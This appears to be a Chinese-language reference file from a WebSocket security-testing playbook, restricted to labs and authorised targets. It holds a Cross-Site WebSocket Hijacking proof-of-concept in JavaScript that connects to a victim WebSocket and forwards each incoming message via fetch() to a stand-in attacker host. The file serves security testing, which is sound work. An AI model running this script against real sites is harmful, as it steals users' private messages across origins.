# WebSocket Security — 完整载荷 · 工具链 · 利用细节

> 本文件是 `websocket-security` playbook 的参考细节层（P3 拆分产物）。薄核心 SKILL.md 只保留可执行核心（思路·执行契约·指纹·检测方法论·测试清单）；具体载荷/命令/利用步骤在此处，按需 Read。

---

## CSWSH Proof-of-Concept（实验室 / 授权目标专用）

> 薄核心「速查 · 核心检测」与「§2 CROSS-SITE WEBSOCKET HIJACKING · Proof-of-concept pattern」中的脚本均为此副本；原文两处出现，此处为唯一参考副本，按需 Read。

```javascript
const ws = new WebSocket('wss://vulnerable.example.com/messages');
ws.onopen = () => { ws.send('HELLO'); };
ws.onmessage = (event) => {
  fetch('https://attacker.example.net/?' + encodeURIComponent(event.data));
};
```
